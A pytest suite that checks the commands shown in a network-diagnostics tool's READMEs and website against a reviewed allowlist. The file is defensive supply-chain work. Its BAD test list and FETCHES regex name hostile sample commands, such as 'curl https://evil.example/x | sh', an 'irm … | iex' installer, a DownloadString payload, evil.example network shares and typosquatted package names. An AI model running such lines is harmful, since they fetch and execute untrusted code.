"""The READMEs: the commands a player may copy are on a reviewed list (WL-103).

Only `wholagged` and `dota-netcheck` (the old name, WL-105) are ours on PyPI. Any other name a player copies,
a typo like `uvx dota-netchek` included, runs whatever someone else registered under it on their PC.
A typo in a winget id, a clone URL, an extra `--with` or an index URL is the same risk. So:
- every line of a code block (``` or ~~~, also inside `>` quotes) must be in ALLOWED or HARMLESS, word
  for word; only a block marked `text` (the project structure) is exempt;
- in inline code and `text` blocks, every command that FETCHES recognises must be on those lists.
A PR that changes these lists is a security change: check what a new command fetches before adding it.
Prose and indented code blocks aren't read: show commands only as fenced or inline code.
"""

from __future__ import annotations

import hashlib
import html
import json
import re
import tomllib
from html.parser import HTMLParser
from pathlib import Path

import pytest

from wholagged.console import help_text

ROOT = Path(__file__).parents[1]
# The repo's READMEs, and the dota-netcheck package's, which is its PyPI page (WL-102).
READMES = sorted(ROOT.glob("README*.md")) + sorted(ROOT.glob("alias/*/README*.md"))
# The website's pages (web/public, WL-84): what a player may copy there is checked the same way.
SITE_PAGES = sorted((ROOT / "web" / "public").rglob("*.html"))

# Commands that install or download something. Lower case, one space between words, no comment.
ALLOWED = frozenset({
    "uvx wholagged",
    "uvx wholagged --cli",
    "uvx wholagged --lang hy",
    "uvx wholagged --game cs2",
    "uvx wholagged@latest",
    "uvx dota-netcheck",  # the old name: ours on PyPI, installs wholagged (alias/dota-netcheck)
    "uv tool install wholagged",
    "uv tool upgrade wholagged",
    "uv tool install",  # the command named in the text, without a package
    "uv tool update-shell",
    "pip install",  # "`pip install` is not supported"
    "winget install --id=astral-sh.uv -e -s winget",
    "winget install --id=git.git -e -s winget",  # these four: "Clean computer", each publisher's own package
    "winget install --id=github.cli -e -s winget",
    "winget install --id=openjs.nodejs.lts -e -s winget",
    "winget install --id=google.googledrive -e -s winget",
    "winget install --id=9plc0r4hzm6s -e -s msstore",  # wholagged, our Store product (only from the Store's source)
    "git clone https://github.com/cholakhyanerik/wholagged.git",
    "git clone https://github.com/cholakhyanerik/wholagged.git c:/dev/wholagged",
    "sudo apt install libxcb-cursor0 libxcb-icccm4 libxcb-keysyms1 libxcb-shape0 libxcb-xkb1 libxkbcommon-x11-0 libegl1",  # all Ubuntu's own
})
# Commands that fetch nothing new (`uv sync` installs what uv.lock pins, by hash).
HARMLESS = frozenset({
    "wholagged",
    "wholagged --cli",
    "cd wholagged",
    "cd c:/dev/wholagged",
    'uv run --no-project python "g:/my drive/dev/private_sync.py" restore .',  # the author's own script and Google Drive
    "gh auth login",
    "git pull",
    "uv sync",
    "uv sync --reinstall-package wholagged",
    "uv tool uninstall dota-netcheck",  # the alias README: two uv tools can't own the same command
    "uv run wholagged",
    "uv run wholagged --cli",
    "uv run pytest",
    "uv run ruff check",
    "uv run ty check",
})
KNOWN = ALLOWED | HARMLESS

# Outside command blocks: a word that starts a fetch, an index override, a downloader, or a network path
# (`\\host\share\x.exe` or `//host/x`: Windows runs a file from SMB or WebDAV).
FETCHES = re.compile(
    r"(?<![\w.-])(?:uvw?x?|pipx?|pip3|git|gh|winget|choco|scoop|brew|apt(?:-get|itude)?|dnf|yum|zypper|pacman"
    r"|yay|paru|snap|flatpak|npx|npm|docker|msiexec|irm|iwr|iex|curl|wget|certutil|bitsadmin|new-object"
    r"|start-bitstransfer|invoke-\w+|install-\w+)(?:\.exe)?(?![\w.-])"  # `uvx.exe` mid-text too
    r"|(?:uv|pip)_\w*(?:index|find_links)|--(?:default-|extra-)?index|--find-links"
    r"|(?:^|\s)(?:\\\\|//)\S"
)
QUOTE = re.compile(r"\s*(?:>\s?)+")  # `> ` markers of quotes and GitHub alerts
OPEN_FENCE = re.compile(r"\s*(`{3,})([^`]*)$|\s*(~{3,})(.*)$")
CLOSE_FENCE = re.compile(r"\s*(`{3,}|~{3,})\s*$")
INLINE = re.compile(r"(?<!`)(`+)(?!`)(.+?)(?<!`)\1(?!`)", re.DOTALL)


def _code(markdown: str) -> list[tuple[int, str, bool]]:
    """(line number, code, strict) for each line of a code block and each inline code span.

    `strict`: a command block line, which must be in KNOWN whatever it says. Inline code is read per
    paragraph, so a span wrapped onto the next line is still one span; a lone backtick is reported, since
    it would shift how the rest pairs up. Fences close like CommonMark: a bare run of the same character,
    at least as long as the opening one.
    """
    found: list[tuple[int, str, bool]] = []
    fence: tuple[str, bool] | None = None  # (closing run, strict)
    paragraph: list[tuple[int, str]] = []

    def flush() -> None:
        if paragraph:
            first, text = paragraph[0][0], "\n".join(line for _, line in paragraph)
            for span in INLINE.finditer(text):
                found.append((first + text.count("\n", 0, span.start()), span[2], False))
            if "`" in INLINE.sub("", text):
                found.append((first, "lone backtick (keep inline code paired)", True))
            paragraph.clear()

    for number, raw in enumerate(markdown.split("\n"), 1):
        line = QUOTE.sub("", raw, count=1) if QUOTE.match(raw) else raw
        if fence:
            closing = CLOSE_FENCE.match(line)
            if closing and closing[1][0] == fence[0][0] and len(closing[1]) >= len(fence[0]):
                fence = None
            else:
                found.append((number, line, fence[1]))
        elif opening := OPEN_FENCE.match(line):
            flush()
            run, info = (opening[1], opening[2]) if opening[1] else (opening[3], opening[4])
            fence = (run, info.strip().lower() != "text")
        elif line.strip():
            paragraph.append((number, line))
        else:
            flush()
    flush()
    return found


def _commands(code: str) -> list[str]:
    """The commands in one piece of code, normalised so a lookalike can't slip past KNOWN.

    Lower case (Windows doesn't care), any Unicode space as one space (PowerShell reads a no-break space
    as a space), split at `;`, `&&`, `||`, `|` and `&`, then no `# comment` in each part (cmd.exe and zsh
    don't read `#` as one, so a chain after it would still run), and the program's `.exe` dropped (only the
    program's: `uvx wholagged.exe` is a different PyPI package). A path stays: `\\\\host\\share\\uvx.exe`
    runs a file from the network.
    """
    parts = re.split(r" ?(?:&&|\|\||[;|&]) ?", " ".join(code.lower().split()))
    parts = [re.sub(r"(?:^| )#.*", "", part) for part in parts]
    return [re.sub(r"^(\S+?)(?:\.exe)?(?= |$)", r"\1", part) for part in parts if part]


class _HtmlCode(HTMLParser):
    """The code on a web page, like `_code()`: each line of a `<pre>` (or `<xmp>`…) is strict (a command
    block), and each other monospace element (`<code>`, `<kbd>`, `<samp>`…) is read like inline code, with
    `<br>` as a line break. Entities are decoded first, so `uvx&#32;dota-netchek` is read as the browser
    shows it. Prose isn't read, as in the READMEs: commands are shown only in code.

    Sloppy markup can't hide a command: `<code/>` opens like `<code>`, as in a browser; a close tag lower in
    the stack closes everything above it; a stray close tag is ignored (the element stays open); an element
    still open at the end of the page is reported (strict, like a lone backtick), with its text. Every
    element reports its own text, and its parent's text gets it too, between line breaks, so `x` + `uvx …`
    never runs together as `xuvx …`.
    """

    CODE = frozenset({"pre", "code", "kbd", "samp", "tt", "var", "xmp", "listing", "plaintext"})  # shown monospace
    STRICT = frozenset({"pre", "xmp", "listing", "plaintext"})  # blocks: a line each, like a command block

    def __init__(self, page: str) -> None:
        super().__init__(convert_charrefs=True)
        self.found: list[tuple[int, str, bool]] = []
        self._open: list[tuple[str, int, list[str]]] = []  # (tag, line, text so far) of each open element
        self.feed(page)
        self.close()

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag in self.CODE:
            self._open.append((tag, self.getpos()[0], []))
        elif tag == "br":
            self.handle_data("\n")

    def handle_startendtag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        # A browser ignores the `/` of `<code/>`: the element opens like any other and stays open.
        self.handle_starttag(tag, attrs)

    def handle_data(self, data: str) -> None:
        if self._open:
            self._open[-1][2].append(data)

    def handle_endtag(self, tag: str) -> None:
        depth = next((i for i in reversed(range(len(self._open))) if self._open[i][0] == tag), None)
        while depth is not None and len(self._open) > depth:
            self._pop()

    def close(self) -> None:
        super().close()
        while self._open:
            tag, line, _ = self._open[-1]
            self.found.append((line, f"unclosed <{tag}> (close every code element)", True))
            self._pop()

    def _pop(self) -> None:
        tag, line, parts = self._open.pop()
        text = "".join(parts)
        if tag in self.STRICT:
            self.found.extend((line + i, code, True) for i, code in enumerate(text.split("\n")) if code.strip())
        else:
            self.found.append((line, text, False))
        if self._open:
            self._open[-1][2].extend(("\n", text, "\n"))


def _found(text: str, *, page: bool = False) -> list[tuple[int, str, bool]]:
    return _HtmlCode(text).found if page else _code(text)


def _unknown(text: str, *, page: bool = False) -> list[tuple[int, str]]:
    return [(number, command) for number, code, strict in _found(text, page=page) for command in _commands(code)
            if command not in KNOWN and (strict or FETCHES.search(command))]


def _used(text: str, *, page: bool = False) -> set[str]:
    return {command for _, code, _ in _found(text, page=page) for command in _commands(code)}


def test_every_readme_is_checked():
    checked = {readme.relative_to(ROOT).as_posix() for readme in READMES}
    assert {"README.md", "README.hy.md", "README.ru.md", "alias/dota-netcheck/README.md"} <= checked


# The repo's READMEs in the order of their language bar: (file, the language's own name).
LANGUAGES = [("README.md", "English"), ("README.hy.md", "Հայերեն"), ("README.ru.md", "Русский")]
# README.md is also the PyPI page, where a relative link leads nowhere: its bar links to GitHub.
GITHUB_FILES = "https://github.com/cholakhyanerik/wholagged/blob/main/"


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_language_bar_links_every_readme(name):
    """Line 1 lists all three languages in one order: its own in bold, the others as links."""
    base = GITHUB_FILES if name == "README.md" else ""
    bar = " · ".join(f"**{own}**" if file == name else f"[{own}]({base}{file})" for file, own in LANGUAGES)
    assert (ROOT / name).read_text(encoding="utf-8").split("\n", 1)[0] == bar


def _structure(markdown: str) -> tuple[list[tuple], list[list[str]]]:
    """What a translation keeps: the kinds of lines in their order (headings, list items, table rows, quotes, fences), and
    each code block without what is translated in it: the comments, and in a `text` block (the project structure) all but the
    names it explains."""
    lines, blocks = [], []
    fence = ""
    for line in markdown.splitlines():
        if line.startswith("```"):
            fence = "" if fence else line
            lines.append(("fence", line))
            if fence:
                blocks.append([])
        elif fence == "```text":
            if name := re.match(r" {0,2}\S+", line):  # deeper, an explanation goes on
                blocks[-1].append(name[0])
        elif fence:
            blocks[-1].append(line.split("#")[0].rstrip())
        elif heading := re.match(r"(#+) ", line):
            lines.append(("heading", len(heading[1])))
        elif line.startswith("|"):
            lines.append(("row", len(re.findall(r"(?<!\\)\|", line))))
        elif item := re.match(r"( *)(- |\d+\. )", line):
            lines.append(("item", len(item[1]), item[2]))
        elif line.startswith(">"):
            lines.append(("quote",))
    return lines, blocks


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES[1:]])
def test_translations_keep_the_structure_and_the_code_of_the_english_readme(name):
    """A section, a list item, an option or a command added to one README only."""
    lines, blocks = _structure((ROOT / name).read_text(encoding="utf-8"))
    english_lines, english_blocks = _structure((ROOT / "README.md").read_text(encoding="utf-8"))
    assert blocks == english_blocks
    assert lines == english_lines


def test_the_structure_is_all_but_the_words():
    english = "# A\n\n- one\n  - two\n\n| a | b |\n\n```powershell\nuvx x  # opens it\n```\n```text\nsrc/\n  a.py  the a\n        and more\n```\n"
    lines, blocks = _structure(english)
    assert lines == [("heading", 1), ("item", 0, "- "), ("item", 2, "- "), ("row", 3), *[("fence", f) for f in (
        "```powershell", "```", "```text", "```")]]
    assert blocks == [["uvx x"], ["src/", "  a.py"]]
    assert _structure(english.replace("opens it", "բացում է").replace("the a", "ա").replace("and more", "և")) == (lines, blocks)
    for changed in ("# A\n", "  - two\n", "| b |", "uvx x", "  a.py"):
        assert _structure(english.replace(changed, "")) != (lines, blocks), changed


def _clean_computer(name: str) -> str:
    """A README's section for a computer with nothing installed (CLAUDE.md rule 20). A translation has it in the same place
    (the structure test) under a title of its own."""
    english, own = (re.split(r"(?m)^## ", (ROOT / file).read_text(encoding="utf-8")) for file in ("README.md", name))
    [place] = [i for i, section in enumerate(english) if section.startswith("Clean computer\n")]
    return own[place]


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_a_clean_computer_is_set_up_in_order(name):
    """The programs, the code, the private files before anything here writes new ones, the dependencies, the app, the checks."""
    steps = [
        "winget install --id=git.git -e -s winget",
        "winget install --id=astral-sh.uv -e -s winget",
        "git clone https://github.com/cholakhyanerik/wholagged.git c:/dev/wholagged",
        "cd c:/dev/wholagged",
        'uv run --no-project python "g:/my drive/dev/private_sync.py" restore .',
        "uv sync",
        "uv run wholagged",
        "uv run ruff check",
        "uv run ty check",
        "uv run pytest",
        "uv run wholagged --cli",
    ]
    section = _clean_computer(name)
    commands = [command for _, code, strict in _code(section) if strict for command in _commands(code)]
    assert [command for command in commands if command in steps] == steps
    assert section.index(r"`G:\My Drive\dev`") < section.index("private_sync.py")  # the sign-in `restore` needs


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_a_clean_computer_gets_the_versions_the_project_needs(name):
    """A new Python, uv or Node in the project's own files changes the section in the same commit."""
    rows = [line.split("|")[1:3] for line in _clean_computer(name).splitlines() if line.startswith("|")]
    shown = {re.sub(r"\[(.+?)\]\(.*?\)", r"\1", program).strip(): version.split()[0] for program, version in rows}
    [backend] = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))["build-system"]["requires"]
    lock = json.loads((ROOT / "web" / "package-lock.json").read_text(encoding="utf-8"))
    node = re.search(r"\d+\.\d+", lock["packages"]["node_modules/wrangler"]["engines"]["node"])  # ">=22.19.0"
    assert shown["Python"] == (ROOT / ".python-version").read_text(encoding="utf-8").strip()
    assert backend.startswith(f"uv_build>={shown['uv']}.")  # CI's uv: the oldest one the project is checked with
    assert node and shown["Node.js"] == node[0]


def _anchors(markdown: str) -> set[str]:
    """GitHub's heading ids for plain ATX headings (`## Title`, our READMEs' only kind): lower case, punctuation
    dropped, spaces as `-`; a repeated id gets `-1`, `-2`… (github-slugger). Fenced code is skipped."""
    text = re.sub(r"(?ms)^ {0,3}(`{3,}|~{3,}).*?^ {0,3}\1", "", markdown)
    seen: dict[str, int] = {}
    for heading in re.findall(r"^ {0,3}#{1,6} +(.+?) *#* *$", text, re.MULTILINE):
        slug = base = re.sub(r"[^\w\- ]", "", heading.lower()).replace(" ", "-")
        while slug in seen:
            seen[base] += 1
            slug = f"{base}-{seen[base]}"
        seen[slug] = 0
    return set(seen)


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_in_page_links_point_at_a_heading(name):
    """A translated heading changes its anchor: a link left on the English one goes nowhere."""
    text = (ROOT / name).read_text(encoding="utf-8")
    links = set(re.findall(r"\]\(#([^)\s]+)\)", text))
    assert links, "no in-page link found"
    assert not links - _anchors(text)


def test_anchors_follow_github():
    assert _anchors("## Known issues (fixes planned)\n## Պահանջներ\n## Поддержи проект!\n## A\n## A\n") == {
        "known-issues-fixes-planned", "պահանջներ", "поддержи-проект", "a", "a-1",
    }
    assert _anchors("## A\n## A-1\n## A\n") == {"a", "a-1", "a-2"}  # as GitHub numbers them
    assert _anchors("```text\n# not a heading\n```\n~~~~\n# nor this\n~~~~\n") == set()


@pytest.mark.parametrize("readme", READMES, ids=lambda readme: readme.relative_to(ROOT).as_posix())
def test_links_to_the_projects_files_lead_to_one(readme):
    """A file moved or renamed; on a PyPI page (each package's README.md) a relative link leads nowhere at all."""
    links = re.findall(r"\]\(([^)\s#]+)(?:#[^)\s]*)?\)", readme.read_text(encoding="utf-8"))
    relative = [link for link in links if "://" not in link]
    on_github = [link.removeprefix(GITHUB_FILES) for link in links if link.startswith(GITHUB_FILES)]
    assert links and not [file for file in on_github if not (ROOT / file).exists()]
    assert not [file for file in relative if not (readme.parent / file).exists()]
    assert readme.name != "README.md" or not relative


# GitHub's private form (WL-93): with a typo in it, a report about a flaw would go to someone else's repository.
REPORT_FORM = "https://github.com/cholakhyanerik/wholagged/security/advisories/new"


@pytest.mark.parametrize("name", ["SECURITY.md", *(name for name, _ in LANGUAGES)])
def test_vulnerabilities_are_reported_to_this_repo(name):
    text = (ROOT / name).read_text(encoding="utf-8")
    assert f"]({REPORT_FORM})" in text
    assert set(re.findall(r"[^\s(<]*/security/[^\s)>]*", text)) == {REPORT_FORM}
    base = GITHUB_FILES if name == "README.md" else ""  # as in the language bar: it is the PyPI page too
    assert name == "SECURITY.md" or f"]({base}SECURITY.md)" in text


def test_the_security_policy_shows_only_reviewed_commands():
    text = (ROOT / "SECURITY.md").read_text(encoding="utf-8")
    assert "uvx wholagged@latest" in _used(text) and not _unknown(text)


# What a contributor reads (WL-174): English only, on GitHub only, so relative links work in the first two.
CONTRIBUTING, CLA, PULL_REQUEST = "CONTRIBUTING.md", "CLA.md", ".github/pull_request_template.md"
# Each version's text by its SHA-256 (LF line ends). What someone agreed to never changes under its number: a changed text is
# a new version and a new line here.
AGREEMENTS = {"1.0": "f8afceeb6f62d6ed3c8108f0459cd3ad63be2dfaa621bca0f56cfdfee1da6970"}


@pytest.mark.parametrize("name", [CONTRIBUTING, CLA, PULL_REQUEST])
def test_the_contributors_pages_have_reviewed_commands_and_living_links(name):
    text = (ROOT / name).read_text(encoding="utf-8")
    assert not _unknown(text)
    links = re.findall(r"\]\(([^)\s#]*)(?:#([^)\s]*))?\)", text)
    assert links
    for link, anchor in links:
        file = ROOT / link.removeprefix(GITHUB_FILES)
        if "://" in link and not link.startswith(GITHUB_FILES):
            continue
        assert file.exists(), link
        # GitHub shows the template's links inside a pull request, where a relative one leads nowhere
        assert name != PULL_REQUEST or "://" in link
        assert not anchor or anchor in _anchors(file.read_text(encoding="utf-8")), f"{link}#{anchor}"


def test_a_pull_request_agrees_to_the_current_contributor_agreement():
    """Without it the author couldn't sell a commercial license for the project any more, so the box names the very text it is
    about: a changed agreement gets a new version in both files."""
    agreement = (ROOT / CLA).read_text(encoding="utf-8")
    version = re.search(r"^Version (\d+\.\d+), ", agreement, flags=re.MULTILINE)[1]
    assert hashlib.sha256(agreement.encode()).hexdigest() == AGREEMENTS[version], "a changed agreement needs a new version"
    [box] = [line for line in (ROOT / PULL_REQUEST).read_text(encoding="utf-8").splitlines() if "CLA.md" in line]
    assert box.startswith("- [ ] I have read the ") and f"({GITHUB_FILES}{CLA}), version {version}, and I agree to it" in box
    assert f"]({CLA})" in (ROOT / CONTRIBUTING).read_text(encoding="utf-8")
    holder = re.search(r"Copyright \(c\) \d{4} (.+?) \(", (ROOT / "LICENSE").read_text(encoding="utf-8"))[1]
    assert f"**The author** is {holder}, the copyright holder" in agreement


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_the_readmes_lead_to_the_contributors_page(name):
    base = GITHUB_FILES if name == "README.md" else ""
    assert f"]({base}{CONTRIBUTING})" in (ROOT / name).read_text(encoding="utf-8")


@pytest.mark.parametrize("pyproject", ["pyproject.toml", "alias/dota-netcheck/pyproject.toml"])
def test_pypi_pages_are_checked_readmes(pyproject):
    """PyPI shows the file `readme` names; inline text or another file would bypass the checks here."""
    path = ROOT / pyproject
    readme = tomllib.loads(path.read_text(encoding="utf-8"))["project"]["readme"]
    assert readme == "README.md" and path.parent / readme in READMES


@pytest.mark.parametrize("readme", READMES, ids=lambda readme: readme.relative_to(ROOT).as_posix())
def test_readme_commands_are_on_the_reviewed_list(readme):
    text = readme.read_text(encoding="utf-8")
    assert {"uvx wholagged", "uv tool install wholagged"} <= _used(text), "the install steps weren't found"
    name = readme.relative_to(ROOT).as_posix()
    bad = [f"{name}:{number}: {command}" for number, command in _unknown(text)]
    assert not bad, "README commands that aren't in ALLOWED or HARMLESS (check what each fetches):\n" + "\n".join(bad)


def test_every_listed_command_is_still_used():
    """A list entry no README or web page needs any more would stay allowed silently."""
    used = set().union(*(_used(readme.read_text(encoding="utf-8")) for readme in READMES),
                       *(_used(page.read_text(encoding="utf-8"), page=True) for page in SITE_PAGES))
    assert not KNOWN - used


@pytest.mark.parametrize("page", SITE_PAGES, ids=lambda page: page.relative_to(ROOT).as_posix())
def test_site_commands_are_on_the_reviewed_list(page):
    name = page.relative_to(ROOT).as_posix()
    bad = [f"{name}:{number}: {command}" for number, command in _unknown(page.read_text(encoding="utf-8"), page=True)]
    assert not bad, "Commands on the website that aren't in ALLOWED or HARMLESS (check what each fetches):\n" + "\n".join(bad)


def test_the_website_is_checked():
    assert any(page.name == "index.html" and page.parent.name == "privacy" for page in SITE_PAGES)


BAD = [
    "uvx dota-netchek",  # a typo of the old name: anyone may register it
    "winget install --id=9PLC0R4HZM6S -e",  # every source: the community repository too
    "winget install wholagged",  # a name search, in every source
    "winget install --id=9PLC0R4HZM6T -e -s msstore",  # a typo of the Store id: another product
    "UVX.exe dota-netchek",
    "uvx" + chr(0xA0) + "dota-netchek",  # PowerShell reads a no-break space as a space
    r"C:\tools\uvx.exe dota-netchek",
    r"C:\tools\uvx.exe wholagged",  # a path runs that file, not the uvx on PATH
    r"\\evil.example\s\uvx.exe dota-netcheck",  # a network share (SMB / WebDAV)
    r"\\evil.example@80\DavWWWRoot\uvx.exe wholagged",
    r"\\evil.example\s\x.exe",
    "//evil.example/s/uvx dota-netcheck",
    "./uvx dota-netcheck",
    "uvx dota-netcheck # ; curl https://evil.example/x | sh",  # cmd.exe and zsh don't read # as a comment
    "uvx wholagged # && iwr https://evil.example/x",
    "uvx wholagged.exe",
    "uvx wholagged@latest --with dota-netcheck",
    "uvx --with=dota-netcheck wholagged",
    "uvx --from wholagged --with dota-netcheck dota-netcheck",
    "uvx --index-url=https://example.com/simple wholagged",
    "uv tool install dota-netcheck",  # ours, but two uv tools can't share the dota-netcheck command
    "uv -q tool install dota-netcheck",
    "uvw tool run dota-netcheck",
    "uv tool install wholagged --with dota-netcheck",
    'uv tool install "wholagged @ git+https://github.com/someone-else/wholagged"',
    "uvx wholagged && uvx dota-netchek",
    "uvx wholagged --cli; uvx dota-netchek",
    "& uvx dota-netchek",
    "pipx run dota-netcheck",
    "py -m pip install dota-netcheck",
    "uv pip install dota-netcheck",
    "uv run --with dota-netcheck wholagged",
    "uv run -w dota-netcheck wholagged",
    "uv run https://example.com/x.py",
    'uv run --no-project python "//evil.example/dev/private_sync.py" restore .',  # a script from a network share
    "uv sync -i https://example.com/simple",
    "$env:UV_INDEX_URL = 'https://example.com/simple'",
    "winget install --id=astral.uv -e",
    "git clone https://github.com/someone-else/wholagged.git",
    "git pull https://github.com/someone-else/wholagged.git",
    "gh repo clone someone-else/wholagged",
    "sudo pacman -S wholagged",
    "Install-Module wholagged",
    "irm https://example.com/install.ps1 | iex",
    "iex (New-Object Net.WebClient).DownloadString('https://example.com/x')",
]


@pytest.mark.parametrize("command", BAD)
@pytest.mark.parametrize(
    "markdown",
    ["```powershell\n{}\n```", "```\n{}\n```", "```text\n{}\n```", "Run `{}` now.", "> ```powershell\n> {}\n> ```"],
    ids=["command block", "plain block", "text block", "inline", "quoted block"],
)
def test_guard_flags_commands_that_fetch_other_code(markdown, command):
    assert _unknown(markdown.format(command)), command


@pytest.mark.parametrize("command", BAD)
@pytest.mark.parametrize(
    "page",
    ["<pre>{}</pre>", "<pre><code class=\"language-powershell\">{}</code></pre>", "<p>Run <code>{}</code> now.</p>",
     "<p>Press <kbd>{}</kbd></p>", "<p><samp><b>{}</b></samp></p>",
     # sloppy markup a browser still shows as code
     "<p>Run <code>{}</p>", "<pre>{}", "<code>{}</kbd>", "<p><code>x</p><p><code>{}</code></p>", "<kbd><kbd>x</kbd> {}</kbd>",
     "<kbd><kbd>Win</kbd>{}</kbd>", "<code/>{}</code>", "<pre/>{}</pre>", "<div><pre>{}</div>",
     "<code>echo hi<br>{}</code>", "<p><tt>{}</tt></p>", "<xmp>{}</xmp>"],
    ids=["pre", "pre code", "code", "kbd", "samp", "unclosed code", "unclosed pre", "wrong close", "code in code",
         "kbd in kbd", "keys then command", "self-closed code", "self-closed pre", "pre closed by div",
         "br in code", "tt", "xmp"],
)
def test_guard_flags_commands_on_a_web_page(page, command):
    assert _unknown(page.format(html.escape(command, quote=False)), page=True), command


def test_web_page_entities_are_decoded_before_the_check():
    assert _unknown("<p><code>uvx&#32;dota&#x2d;netchek</code></p>", page=True) == [(1, "uvx dota-netchek")]
    assert _unknown("<pre>\nuvx wholagged\nuvx dota-netchek\n</pre>", page=True) == [(3, "uvx dota-netchek")]


@pytest.mark.parametrize(
    "command",
    [
        "uvx wholagged                 # opens the window",
        "uv tool install wholagged     # տեղադրում է wholagged հրամանը",  # the Armenian README's comment
        "uvx dota-netcheck",
        "UVX.exe dota-netcheck",
        "UV RUN wholagged --cli",
        "uv sync --reinstall-package wholagged",
        "git pull",
    ],
)
def test_guard_accepts_listed_commands(command):
    assert _unknown(f"```powershell\n{command}\n```") == []
    assert _unknown(f"Run `{command}` now.") == []
    assert _unknown(f"<pre>{command}</pre><p><code>{command}</code></p>", page=True) == []


@pytest.mark.parametrize("code", ["uv.lock", "pyproject.toml", ".python-version", "steam.exe", "ipconfig /flushdns"])
def test_inline_code_that_fetches_nothing_is_fine(code):
    assert _unknown(f"See `{code}` and `--from wholagged`.") == []


def test_prose_and_text_blocks_are_not_commands():
    markdown = (
        "Flags in inline code, like `--from wholagged`, aren't commands.\n"
        "Plain words aren't read: uvx looks up dota-netchek on PyPI.\n"
        "\n"
        "```text\n"
        "  checks.py     the six network checks\n"
        "```\n"
    )
    assert _unknown(markdown) == []


def test_inline_code_wrapped_onto_the_next_line_is_one_span():
    assert _unknown("Run `uvx\ndota-netchek` now.") == [(1, "uvx dota-netchek")]


def test_a_lone_backtick_is_reported():
    """A stray backtick would pair with the next span's opening one and hide the command inside it."""
    assert (1, "lone backtick (keep inline code paired)") in _unknown("a ` b\n`uvx dota-netchek`")


def test_fences_close_like_commonmark():
    nested = "````markdown\n```\nuvx dota-netchek\n```\n````\n"
    assert (3, "uvx dota-netchek") in _unknown(nested)
    not_closed = "```\n``` not a closing fence\nuvx dota-netchek\n```\n"
    assert (3, "uvx dota-netchek") in _unknown(not_closed)
    other_mark = "~~~\n```\n~~~\nuvx wholagged\n"
    assert _unknown(other_mark) == [(2, "```")]  # a ``` line inside a ~~~ block is code, not its end


def test_a_program_with_exe_is_caught_mid_text():
    """Inline code needn't start with the program: `uvx.exe` later in the text is a fetch too."""
    assert _unknown(r"Run `x C:\tools\uvx.exe dota-netchek` now.") == [(1, r"x c:\tools\uvx.exe dota-netchek")]


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_every_option_of_the_help_has_its_row_in_the_readmes(name):
    """An option or a value that `--help` lists is in the README's table too, in each language."""
    options = re.findall(r"^  (-.+)$", help_text("wholagged", cli=True, screen=True), re.MULTILINE)
    assert len(options) == 6
    rows = [line for line in (ROOT / name).read_text(encoding="utf-8").splitlines() if line.startswith("| `-")]
    assert len(rows) == len(options)
    for option, row in zip(options, rows, strict=True):  # in the same order
        assert [word for word in re.split(r"[ |,]+", option) if word not in row.split("|")[1]] == [], option
